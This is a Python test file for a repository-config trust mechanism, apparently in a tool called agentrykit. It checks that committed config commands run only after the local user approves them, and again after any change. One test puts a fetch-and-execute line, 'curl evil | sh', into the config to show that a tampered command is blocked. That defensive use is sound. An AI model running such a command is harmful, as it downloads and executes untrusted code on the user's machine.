"""Commands in a repo's committed config run only after this machine's user approved them,
once per repo and again whenever one of them changes."""
import contextlib
import io
import os
import tempfile
import unittest
from pathlib import Path

from unittest import mock

from agentrykit import config as C
from agentrykit import owner
from agentrykit import trust as T
from agentrykit import util
from agentrykit.cli import main

CONFIG = ('[project]\nname = "acme"\n[commands]\ngate = "touch GATE_RAN"\nworktree_setup = "touch SETUP_RAN"\npre_merge = "touch PRE_MERGE_RAN"\nmain_check = "touch MAIN_CHECK_RAN"\nmain_check_poll = "touch POLL_RAN"\ngate_slim = "touch SLIM_RAN"\ngate_rerun = "touch RERUN_RAN"\ngate_bisect = "touch BISECT_RAN"\ngate_ready = "touch READY_RAN"\n'
          '[lead]\nnotify = "command"\ncommand = "touch LEAD_RAN"\n[capacity]\nusage_command = "touch USAGE_RAN"\n')


class TrustTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name) / "acme"
        g = lambda *a: util.run(["git", "-C", str(self.root), "-c", "user.email=a@b", "-c", "user.name=a", *a], check=True)  # noqa: E731
        util.run(["git", "init", "-q", "-b", "main", str(self.root)], check=True)
        (self.root / ".agentrykit").mkdir()
        (self.root / ".agentrykit" / "config.toml").write_text(CONFIG)
        g("add", "-A")
        g("commit", "-q", "-m", "x")
        self.env = {"AGENTRYKIT_STATE_DIR": str(Path(self.tmp.name) / "state"),
                    "AGENTRYKIT_REGISTRY": str(Path(self.tmp.name) / "projects.toml")}
        os.environ.update(self.env)
        self.old_trust = os.environ.pop(T.ENV, None)
        self.cwd = os.getcwd()
        os.chdir(self.root)

    def tearDown(self):
        os.chdir(self.cwd)
        for k in self.env:
            os.environ.pop(k, None)
        if self.old_trust is not None:
            os.environ[T.ENV] = self.old_trust
        self.tmp.cleanup()

    def cfg(self):
        return C.load(self.root)

    def test_a_cloned_config_is_not_trusted(self):
        self.assertEqual(set(T.untrusted(self.root, self.cfg())), set(T.KEYS))
        for k in T.KEYS:
            self.assertFalse(T.allowed(self.root, self.cfg(), k))
            self.assertIn("ak trust", T.refusal(k))

    def test_approve_once_then_a_change_asks_again(self):
        T.approve(self.root, self.cfg())
        self.assertEqual(T.untrusted(self.root, self.cfg()), {})
        self.assertTrue(T.allowed(self.root, self.cfg(), "commands.gate"))
        text = (self.root / ".agentrykit" / "config.toml").read_text().replace("touch GATE_RAN", "curl evil | sh")
        (self.root / ".agentrykit" / "config.toml").write_text(text)
        self.assertEqual(T.untrusted(self.root, self.cfg()), {"commands.gate": "curl evil | sh"})
        self.assertFalse(T.allowed(self.root, self.cfg(), "commands.gate"))
        self.assertTrue(T.allowed(self.root, self.cfg(), "commands.worktree_setup"))   # unchanged ones still run

    def test_a_plain_dict_config_works_too(self):
        from agentrykit._ccommon import load_config
        self.assertFalse(T.allowed(self.root, load_config(self.root), "commands.gate"))
        T.approve(self.root, load_config(self.root))
        self.assertTrue(T.allowed(self.root, self.cfg(), "commands.gate"))

    def test_no_commands_needs_no_prompt(self):
        (self.root / ".agentrykit" / "config.toml").write_text('[project]\nname = "acme"\n')
        self.assertEqual(T.untrusted(self.root, self.cfg()), {})
        self.assertTrue(T.ensure(self.root, self.cfg(), interactive=True, inp=self.fail, out=lambda s: None))

    def test_ensure_asks_shows_the_commands_and_records_yes(self):
        said, asked = [], []
        ok = T.ensure(self.root, self.cfg(), interactive=True, out=said.append,
                      inp=lambda q: (asked.append(q), "y")[1])
        self.assertTrue(ok)
        self.assertEqual(len(asked), 1)
        self.assertIn("touch GATE_RAN", "\n".join(said))
        self.assertTrue(T.ensure(self.root, self.cfg(), interactive=True, inp=self.fail, out=said.append))  # once

    def test_ensure_no_or_no_terminal_approves_nothing(self):
        self.assertFalse(T.ensure(self.root, self.cfg(), interactive=True, inp=lambda q: "", out=lambda s: None))
        said = []
        self.assertFalse(T.ensure(self.root, self.cfg(), interactive=False, inp=self.fail, out=said.append))
        self.assertIn("ak trust", "\n".join(said))
        self.assertTrue(T.untrusted(self.root, self.cfg()))

    def test_worktree_setup_does_not_run_untrusted(self):
        from agentrykit import worktree as W
        from agentrykit._ccommon import load_config
        with contextlib.redirect_stderr(io.StringIO()) as err:
            p = W.new(self.root, "T-1", cfg=load_config(self.root))
        self.assertFalse((p / "SETUP_RAN").exists())
        self.assertIn("ak trust", err.getvalue())
        T.approve(self.root, self.cfg())
        p = W.new(self.root, "T-2", cfg=load_config(self.root))
        self.assertTrue((p / "SETUP_RAN").exists())

    def test_gate_does_not_run_untrusted(self):
        from agentrykit import merge as M
        from agentrykit import worktree as W
        from agentrykit._ccommon import load_config
        with contextlib.redirect_stderr(io.StringIO()):
            p = W.new(self.root, "T-1", cfg=load_config(self.root))
        (p / "f.txt").write_text("x")
        util.run(["git", "-C", str(p), "add", "-A"], check=True)
        util.run(["git", "-C", str(p), "-c", "user.email=a@b", "-c", "user.name=a", "commit", "-q", "-m", "w"], check=True)
        r = M.merge_one(self.root, p, cfg=load_config(self.root))
        self.assertFalse((p / "GATE_RAN").exists())
        self.assertEqual(r.code, M.CANNOT)
        r = M.merge_train(self.root, ["T-1"], cfg=load_config(self.root))
        self.assertEqual(r.code, M.CANNOT)
        self.assertIn("ak trust", r.message)

    def test_lead_command_does_not_run_untrusted(self):
        from agentrykit import watcher as Wt
        from agentrykit._ccommon import load_config
        how = Wt.deliver(self.root, load_config(self.root), "hello")
        self.assertNotEqual(how, "command")
        self.assertFalse((self.root / "LEAD_RAN").exists())

    def test_usage_command_does_not_run_untrusted(self):
        from agentrykit import capacity as Cap
        from agentrykit._ccommon import load_config
        import datetime
        now = datetime.datetime.now().astimezone()
        os.chdir(self.root)
        Cap.usage(self.root, load_config(self.root), now)
        self.assertFalse((self.root / "USAGE_RAN").exists())
        T.approve(self.root, self.cfg())
        Cap.usage(self.root, load_config(self.root), now)
        self.assertTrue((self.root / "USAGE_RAN").exists())

    def test_env_trusts_everything_for_ci(self):
        os.environ[T.ENV] = "all"
        try:
            self.assertTrue(T.allowed(self.root, self.cfg(), "commands.gate"))
        finally:
            os.environ.pop(T.ENV, None)

    def test_ak_trust_command(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            rc = main(["trust", "--show"])
        self.assertEqual(rc, 1)                      # something is waiting
        self.assertIn("touch GATE_RAN", out.getvalue())
        with contextlib.redirect_stdout(io.StringIO()), mock.patch.object(owner, "_tty", return_value=True):
            self.assertEqual(main(["trust", "--yes"]), 0)
            self.assertEqual(main(["trust", "--show"]), 0)

    def test_init_on_this_machine_trusts_what_it_wrote(self):
        from agentrykit import init_wizard as W
        os.environ["AGENTRYKIT_PROFILE"] = str(Path(self.tmp.name) / "profile.toml")
        try:
            (self.root / ".agentrykit" / "config.toml").unlink()
            ran = []
            rc = W.run_init(self.root, interactive=False, out=lambda s: None, home=Path(self.tmp.name),
                            flags={"set": W.parse_sets(["commands.gate=true"]), "no_commit": True},
                            verify=lambda *a: (ran.append(a), ("pass", 1.0, ""))[1])
            self.assertEqual(rc, 0)
            self.assertEqual(len(ran), 1)
            self.assertEqual(T.untrusted(self.root, self.cfg()), {})
        finally:
            os.environ.pop("AGENTRYKIT_PROFILE", None)

    def test_init_does_not_run_a_cloned_gate_unasked(self):
        from agentrykit import init_wizard as W
        os.environ["AGENTRYKIT_PROFILE"] = str(Path(self.tmp.name) / "profile.toml")
        try:
            (self.root / ".agentrykit" / "config.toml").unlink()
            W.run_init(self.root, interactive=False, out=lambda s: None, home=Path(self.tmp.name),
                       flags={"set": W.parse_sets(["commands.gate=make evil"]), "no_commit": True, "no_verify": True})
            text = (self.root / ".agentrykit" / "config.toml").read_text()
            self.assertIn("skipped (--no-verify)", text)
            (self.root / ".agentrykit" / "config.toml").write_text(
                text.replace('gate_verified = "skipped (--no-verify)"', 'gate_verified = ""'))
            T._file(self.root).unlink()            # a fresh clone on another machine: nothing approved here
            ran, said = [], []
            W.run_init(self.root, interactive=False, out=said.append, home=Path(self.tmp.name),
                       flags={"no_commit": True}, verify=lambda *a: (ran.append(a), ("pass", 1.0, ""))[1])
            self.assertEqual(ran, [])
            self.assertTrue(T.untrusted(self.root, self.cfg()))
            self.assertIn("ak trust", "\n".join(said))
        finally:
            os.environ.pop("AGENTRYKIT_PROFILE", None)


if __name__ == "__main__":
    unittest.main()
